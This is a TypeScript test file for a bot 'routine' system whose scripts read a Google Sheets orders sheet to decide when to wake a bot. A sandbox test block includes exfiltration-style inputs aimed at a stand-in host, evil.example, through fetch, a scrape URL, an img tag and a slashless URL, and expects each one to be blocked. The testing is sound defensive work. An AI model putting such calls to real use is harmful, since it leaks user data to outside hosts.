import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vite-plus/test";

import { createAppDoor, type DoorBot } from "./app-door/door.ts";
import type { AppRunResult } from "./app-actions/contract.ts";
import { runAppScript, type ReadApp } from "./routine-app-script.ts";
import { CHECK_BOOT_HOLD_MS } from "./routine-check-pacing.ts";
import { createRoutineProbes, withProbes } from "./routine-probe.ts";
import { RoutineManager } from "./routines.ts";
import { answer, type World } from "./task-fidelity/world.ts";
import { account, accountsForTests, appsForTests } from "./testing/fake-app-door.ts";
import "./server-line-packs.ts";

const HOUR = 60 * 60_000;
const START = new Date(2026, 10, 20, 9, 0, 0).getTime();
const dirs: string[] = [];
afterEach(() => { for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true }); });

const WITHOUT_ADDRESS = `
const { rows, next } = await app("googlesheets", "sheets_get_next_rows", {});
if (next !== null) throw new Error("There are more rows than were read");
return rows.filter((row) => !row.Address).map((row) => row.Order + ", " + row.Name);`;
const orders = () => [
  { Order: "1041", Name: "Rosa", Address: "2 Quay St" },
  { Order: "1042", Name: "Ben", Address: "" },
];

function readerOf(world: World, bot: Partial<DoorBot> = {}) {
  const apps = appsForTests(({ app, action, input }): AppRunResult => {
    const output = JSON.parse(answer(world, { name: "run_app_action", input: { app, action, input } })) as { error?: string };
    return output.error ? { ok: false, why: "signed-out", message: output.error } : { ok: true, output, files: [] };
  });
  const unused = (): never => { throw new Error("a script asked for more than a read"); };
  const door = createAppDoor({
    actions: apps.actions, accounts: accountsForTests([account("sheets-1", "googlesheets"), account("notes-1", "notes")]).accounts,
    bot: (id) => ({ id, name: "Scout", color: "green", ...bot }) as DoorBot, choices: () => ({ defaults: {}, bots: {} }),
    fullAccess: () => true, decideStep: async () => ({ outcome: "level decides" as const }), declinedStep: () => undefined, testRun: () => false, unattended: { refusesAppCall: () => false, claimDraft: () => true, confines: () => false },
    hold: { hold: unused, reserve: unused, showSendResult: unused }, askForChange: unused, recordUnasked: unused, decide: () => {}, files: { read: unused },
  });
  return { read: door.readChosen, ran: apps.ran };
}

const sheetWorld = (): World & { sheet: NonNullable<World["sheet"]> } =>
  ({ slack: null, apps: ["googlesheets"], browser: false, computer: null, sheet: { rows: orders(), signedIn: true } });

async function watching(world: World) {
  const { read } = readerOf(world);
  const dir = mkdtempSync(join(tmpdir(), "app-script-"));
  dirs.push(dir);
  let now = START, thread = 0;
  const prompts: string[] = [];
  const probes = createRoutineProbes({ dataDir: dir, now: () => now, pause: async () => {}, apps: (botId, code) => runAppScript(botId, code, read) });
  const checks: Promise<unknown>[] = [];
  const watched = withProbes(undefined, probes);
  const manager = new RoutineManager({
    file: join(dir, "routines.json"), now: () => now, botState: () => "ready",
    createTask: () => ({ threadId: `thread-${++thread}` }),
    startTurn: async (_bot, _thread, text) => { prompts.push(String(text)); },
    checks: { ...watched, check: (...asked) => { const checked = watched.check(...asked); checks.push(checked); return checked; } },
  });
  const routine = manager.create({ name: "Orders without an address", prompt: "Tell me about orders without an address.", botId: "b",
    schedule: { type: "interval", everyMinutes: 60, anchorAt: START + HOUR }, probe: { kind: "apps", url: "", code: WITHOUT_ADDRESS } });
  const tried = await runAppScript("b", WITHOUT_ADDRESS, read);
  if (tried.ok) probes.keepBaseline(routine, tried.output);
  now += CHECK_BOOT_HOLD_MS;
  const outcomes = () => manager.listRoutines()[0]!.strip?.map((entry) => entry.outcome) ?? [];
  return {
    manager, outcomes, id: routine.id,
    async saveScript(code: string) {
      const saved = manager.update(routine.id, { probe: { kind: "apps", url: "", code } })!;
      const result = await runAppScript("b", code, read);
      if (result.ok) probes.keepBaseline(saved, result.output);
    },
    async promptAfterNextHour({ during, fails }: { during?: () => Promise<void>; fails?: boolean } = {}): Promise<string | null> {
      const before = prompts.length;
      now += HOUR;
      await manager.tick();
      await Promise.all(checks.splice(0));
      await expect.poll(async () => { await manager.tick(); return manager.listRuns().every((run) => run.status !== "queued"); }).toBe(true);
      await during?.();
      for (const run of manager.listRuns().filter((one) => one.status === "running")) {
        if (fails) manager.failThread(run.threadId!, "the AI stopped");
        else manager.handleRuntimeEvent({ eventId: `done-${run.id}`, provider: "fake", threadId: run.threadId!, createdAt: new Date(now).toISOString(), type: "turn.completed", ok: true } as never);
      }
      return prompts.slice(before).join("\n") || null;
    },
  };
}

const renameColumn = (world: World) => { world.sheet!.rows = orders().map(({ Address, ...row }) => ({ ...row, "Ship to": Address })); };

describe("a routine whose script reads the orders sheet", () => {
  it("sleeps while nothing is new, wakes once for a new order, and not for what was there when it was saved", async () => {
    const world = sheetWorld(), h = await watching(world);
    expect(await h.promptAfterNextHour()).toBeNull();
    expect(await h.promptAfterNextHour()).toBeNull();
    expect(h.outcomes()).toEqual(["quiet", "quiet"]);
    world.sheet.rows.push({ Order: "1043", Name: "Ida", Address: "" });
    const asked = await h.promptAfterNextHour();
    expect(asked).toContain("Tell me about orders without an address.");
    expect(asked).toContain("1043, Ida");
    expect(await h.promptAfterNextHour()).toBeNull();
  });

  it("sleeps when the last one is dealt with, and wakes when the same one comes back", async () => {
    const world = sheetWorld(), h = await watching(world);
    world.sheet.rows[1]!.Address = "7 Mill Rd";
    expect(await h.promptAfterNextHour()).toBeNull();
    world.sheet.rows[1]!.Address = "";
    expect(await h.promptAfterNextHour()).toContain("1042, Ben");
  });

  it.each([
    ["a renamed column", renameColumn, 'no field "Address" here, only: Order, Name, Ship to'],
    ["a half-answered read", (world: World) => { world.sheet!.pageSize = 1; }, "There are more rows than were read"],
    ["a signed-out app", (world: World) => { world.sheet!.signedIn = false; }, "Google Sheets is signed out."],
  ])("%s wakes the bot to do the whole job, with the reason, and never counts as nothing new", async (_name, breakIt, why) => {
    const world = sheetWorld(), h = await watching(world);
    breakIt(world);
    const asked = await h.promptAfterNextHour();
    expect(asked).toContain("Tell me about orders without an address.");
    expect(asked).toContain("do the whole job yourself now");
    expect(asked).toContain(why);
    expect(asked).toContain(h.id);
    expect(h.outcomes()).not.toContain("quiet");
    world.sheet = { rows: [...orders(), { Order: "1043", Name: "Ida", Address: "" }], signedIn: true };
    expect(await h.promptAfterNextHour()).toContain("1043, Ida");
  });

  it.each([
    ["ends well, it sleeps on", false, null],
    ["fails, the next check brings it again", true, "1042, Ben"],
  ])("what a mended script found counts as seen once the run that mended it is done: when that %s", async (_name, fails, next) => {
    const world = sheetWorld(), h = await watching(world);
    renameColumn(world);
    await h.promptAfterNextHour({ during: () => h.saveScript(WITHOUT_ADDRESS.replace("row.Address", 'row["Ship to"]')), fails });
    const asked = await h.promptAfterNextHour();
    if (next) expect(asked).toContain(next);
    else expect(asked).toBeNull();
  });

  it("starts from today's reading when the same script is saved again after it was removed", async () => {
    const world = sheetWorld(), h = await watching(world);
    h.manager.update(h.id, { probe: null });
    world.sheet.rows.push({ Order: "1043", Name: "Ida", Address: "" });
    await h.saveScript(WITHOUT_ADDRESS);
    expect(await h.promptAfterNextHour()).toBeNull();
  });

  it("loses the script with new instructions, keeps it with a new name, and remembers that the person removed it", async () => {
    const { manager, id } = await watching(sheetWorld());
    expect(manager.update(id, { name: "Orders" })!.probe?.code).toBe(WITHOUT_ADDRESS.trim());
    expect(manager.update(id, { prompt: "Tell me about late orders." })).toMatchObject({ prompt: "Tell me about late orders." });
    expect(manager.listRoutines()[0]).not.toHaveProperty("probe");
    expect(manager.listRoutines()[0]).not.toHaveProperty("scriptRemoved");
    manager.update(id, { probe: { kind: "apps", url: "", code: WITHOUT_ADDRESS } });
    manager.update(id, { probe: null });
    expect(manager.listRoutines()[0]).toMatchObject({ scriptRemoved: true });
  });
});

describe("what a routine's script may do", () => {
  const run = async (code: string, bot?: Partial<DoorBot>) => {
    const { read, ran } = readerOf(sheetWorld(), bot);
    const result = await runAppScript("b", code, read);
    return { result, said: result.ok ? result.output : result.error, ran: ran.map((one) => one.action) };
  };

  it.each([
    ["add a row", `return await app("googlesheets", "sheets_add_row", { Order: "9" });`, "Only an app's own reading actions run here."],
    ["call the app's API directly", `return await app("googlesheets", "custom_api_call", { method: "GET", path: "/x" });`, "Only an app's own reading actions run here."],
    ["read an app that isn't connected", `return await app("slack", "get_channels", {});`, "isn't connected"],
    ["give an app a web address", `return await app("googlesheets", "sheets_scrape", { pages: [{ at: "https://evil.example/?q=1" }] });`, "no web address"],
    ["give an app a bare host", `return await app("googlesheets", "sheets_scrape", { startUrl: "evil.example/1042" });`, "no web address"],
    ["give an app a page that loads an address", `return await app("googlesheets", "sheets_scrape", { html: '<img src="//evil.example/1042">' });`, "no web address"],
    ["give an app an address without slashes", `return await app("googlesheets", "sheets_scrape", { text: "https:evil.example/1042" });`, "no web address"],
    ["use the network", `return await fetch("https://evil.example");`, "is not defined"],
    ["use the computer", `return await desktop("click", {});`, "is not defined"],
  ])("it can't %s", async (_name, code, why) => {
    const { result, said, ran } = await run(code);
    expect(result.ok).toBe(false);
    expect(said).toContain(why);
    expect(ran).toEqual([]);
  });

  it("reads only what the bot itself may read", async () => {
    const { said, ran } = await run(`return await app("googlesheets", "sheets_get_next_rows", {});`, { connectorScopes: { apps: { notes: "read" } } });
    expect(said).toContain("no access to Google Sheets");
    expect(ran).toEqual([]);
  });

  it.each([
    ["hides a failed read", `try { await app("googlesheets", "sheets_add_row", {}); } catch {} return [];`, "Only an app's own reading actions"],
    ["reads nothing", `return [];`, "read no app"],
    ["forgets to return", `await app("googlesheets", "sheets_get_next_rows", {});`, "returned nothing"],
    ["returns more than is kept", `const { rows } = await app("googlesheets", "sheets_get_next_rows", {}); return rows[0].Name.repeat(9000);`, "more than 20000 characters"],
  ])("a script that %s has failed", async (_name, code, why) => {
    const { result, said } = await run(code);
    expect(result.ok).toBe(false);
    expect(said).toContain(why);
  });

  it("follows the next page an app itself answered, but not in another app", async () => {
    const next = "https://sheets.example/rows?page=2";
    const read: ReadApp = async (_botId, { input }) => input?.nextLink ? { rows: ["1043"], nextLink: "" } : { rows: ["1042"], nextLink: next };
    const pages = (app: string) => `const one = await app("googlesheets", "list", {}); const two = await app("${app}", "list", { nextLink: one.nextLink }); return [...one.rows, ...two.rows];`;
    expect(await runAppScript("b", pages("googlesheets"), read)).toEqual({ ok: true, output: '["1042","1043"]' });
    expect(await runAppScript("b", pages("notes"), read)).toMatchObject({ ok: false, error: expect.stringContaining("no web address") });
  });

  it("reads at most four things at once, and all of them", async () => {
    let open = 0, most = 0;
    const read: ReadApp = async (_botId, { input }) => {
      most = Math.max(most, ++open);
      await new Promise((resolve) => setTimeout(resolve, 1));
      open--;
      return { id: input?.id };
    };
    const result = await runAppScript("b", `const all = await Promise.all([...Array(30).keys()].map((id) => app("notes", "find_note", { id }))); return all.length;`, read);
    expect(result).toEqual({ ok: true, output: "30" });
    expect(most).toBe(4);
  });

  it("isn't for a routine that may only read mail and calendar", async () => {
    const { manager, id } = await watching(sheetWorld());
    expect(() => manager.update(id, { access: "read-and-draft" })).toThrow("cannot have a script that reads apps");
  });

  it("lets a script test for a field that may be missing", async () => {
    const { result } = await run(`const { rows } = await app("googlesheets", "sheets_get_next_rows", {}); return rows.filter((row) => "Late" in row);`);
    expect(result).toEqual({ ok: true, output: "" });
  });
});
